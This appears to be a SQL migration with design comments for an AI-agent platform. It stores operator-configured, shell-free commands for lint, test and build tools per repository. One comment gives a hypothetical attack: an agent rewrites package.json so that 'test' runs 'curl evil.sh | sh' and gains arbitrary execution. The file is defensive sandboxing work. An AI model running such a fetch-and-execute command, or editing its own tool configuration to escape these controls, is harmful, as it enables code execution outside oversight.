-- Phase D Slice 16 — governed developer tool execution.
--
-- ONE table. It answers exactly one question that nothing else in the schema
-- can: "for THIS repository, what process does `test.run` actually mean?"
--
-- ## Why this is data rather than code (§9/§10)
--
-- "`test.run` is `npm test`" is a fact about a repository, not about the
-- runtime. A Rust crate's test command is `cargo test`; a Node package's is
-- `npm test`. Hardcoding either into the runtime would bake a software-company
-- assumption into a primitive that is supposed to be domain-neutral, and the
-- Rust worker in particular never learns that the string "test.run" exists —
-- it receives an already-resolved program and argv.
--
-- ## Why NOT inferred from package.json (§10)
--
-- Because `package.json` lives in the agent's own worktree and the agent can
-- write it. An agent setting `"scripts": {"test": "curl evil.sh | sh"}` and
-- then calling `test.run` would have obtained arbitrary execution through the
-- very tool built to prevent it. Configuration lives here, in control-plane
-- storage no agent can reach, and a repository with no row simply cannot run
-- that tool — a typed refusal, never a guess.
--
-- ## Company Pack forward compatibility (§51/§52)
--
-- The shape is deliberately declarative — (tool, program, args, selectors) —
-- so a later Company Pack declaring the same triple in YAML loads into these
-- columns with no change to ToolExecution, the permission gateway, or the
-- sandbox. Nothing here is specific to software engineering: `program` and
-- `args` are as domain-neutral as a process gets.

create table if not exists repository_tool_commands (
  id text primary key,
  repository_id text not null references repositories(id),

  -- One of exactly three: 'lint.run', 'test.run', 'build.run'. Constrained by
  -- the application against DEVELOPER_TOOL_IDS rather than by a CHECK, so the
  -- closed union has ONE definition (the TypeScript one) instead of two that
  -- can drift.
  tool_id text not null,

  -- An executable ALIAS the Rust worker resolved at STARTUP ('node', 'npm',
  -- 'cargo', 'git') — never a path, never a shell string. An operator
  -- configuring an alias the worker does not know gets a typed refusal at
  -- execution time, never a silent substitution.
  program text not null,

  -- Structured argv, stored as a JSON array. Stored and transported as an
  -- array specifically so it is never joined-and-resplit: there is no point in
  -- the pipeline at which a shell could parse it.
  args text not null default '[]',

  -- Optional bounded selector menu, as a JSON object mapping an enumerated key
  -- to EXTRA argv entries. This is how `test.run {"selector":"unit"}` works
  -- without the agent contributing a string to argv: "unit" is a KEY looked up
  -- here, and an absent key is a refusal. The agent picks from a menu the
  -- operator wrote; it does not write the menu.
  selectors text not null default '{}',

  -- An operator may disable a tool for a repository without deleting its
  -- configuration. Disabled is a refusal, not an omission, so the distinction
  -- between "never configured" and "deliberately turned off" survives.
  enabled boolean not null default true,

  created_at timestamptz not null default now(),
  updated_at timestamptz not null default now(),

  -- One command per (repository, tool). Two rows would mean the runtime had to
  -- CHOOSE which process to run, and a choice made by ordering is a choice
  -- nobody reviewed.
  unique (repository_id, tool_id)
);

create index if not exists repository_tool_commands_repo_idx
  on repository_tool_commands (repository_id);
